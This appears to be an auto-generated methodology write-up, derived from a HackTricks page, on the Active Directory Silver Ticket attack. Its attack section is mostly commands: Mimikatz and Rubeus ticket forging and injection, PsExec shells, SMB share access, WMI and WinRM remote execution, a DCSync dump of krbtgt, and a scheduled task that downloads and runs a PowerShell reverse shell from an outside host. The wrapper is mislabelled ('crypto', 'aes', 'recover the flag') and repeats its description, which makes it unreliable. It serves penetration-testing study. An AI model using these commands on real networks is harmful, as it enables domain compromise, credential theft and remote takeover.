# Silver Ticket

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC02E20879C9B417`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/silver-ticket.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/silver-ticket.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

The Silver Ticket attack involves the exploitation of service tickets in Active Directory (AD) environments. This method relies on acquiring the NTLM hash of a service account, such as a computer account, to forge a Ticket Granting Service (TGS) ticket. With this forged ticket, an attacker can access specific services on the network, impersonating any user, typically aiming for administrative privileges. It's emphasized that using AES keys for forging tickets is more secure and less detectable. For ticket crafting, different tools are employed based on the operating system:

## Concept

The Silver Ticket attack involves the exploitation of service tickets in Active Directory (AD) environments. This method relies on acquiring the NTLM hash of a service account, such as a computer account, to forge a Ticket Granting Service (TGS) ticket. With this forged ticket, an attacker can access specific services on the network, impersonating any user, typically aiming for administrative privileges. It's emphasized that using AES keys for forging tickets is more secure and less detectable. For ticket crafting, different tools are employed based on the operating system:

## Objective

Reproduce the documented solution for Silver Ticket and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- On Windows
- CIFS
- HOST
- HOST + RPCSS

## Tools

python, file, impacket

## Phases

### analysis: On Windows

The CIFS service is highlighted as a common target for accessing the victim's file system, but other services like HOST and RPCSS can also be exploited for tasks and WMI queries.

```bash
# Create the ticket
mimikatz.exe "kerberos::golden /domain: /sid: /rc4: /user: /service: /target:"

# Inject the ticket
mimikatz.exe "kerberos::ptt "
.\Rubeus.exe ptt /ticket:

# Obtain a shell
.\PsExec.exe -accepteula \\ cmd
```

### analysis: CIFS

With this ticket you will be able to access the C$ and ADMIN$ folder via SMB (if they are exposed) and copy files to a part of the remote filesystem just doing something like: You will also be able to obtain a shell inside the host or execute arbitrary commands using psexec: {% content-ref url="../lateral-movement/psexec-and-winexec.md" %} psexec-and-winexec.md {% endcontent-ref %}

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

### analysis: HOST

With this permission you can generate scheduled tasks in remote computers and execute arbitrary commands:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://{target_ip}:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### analysis: HOST + RPCSS

With these tickets you can execute WMI in the victim system: Find more information about wmiexec in the following page: {% content-ref url="../lateral-movement/wmicexec.md" %} wmicexec.md {% endcontent-ref %}

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

### analysis: HOST + WSMAN (WINRM)

With winrm access over a computer you can access it and even get a PowerShell: Check the following page to learn more ways to connect with a remote host using winrm: {% content-ref url="../lateral-movement/winrm.md" %} winrm.md {% endcontent-ref %} {% hint style="warning" %} Note that winrm must be active and listening on the remote computer to access it. {% endhint %}

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

### analysis: LDAP

With this privilege you can dump the DC database using DCSync: Learn more about DCSync in the following page:

**Expected:** mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/silver-ticket.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/silver-ticket.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
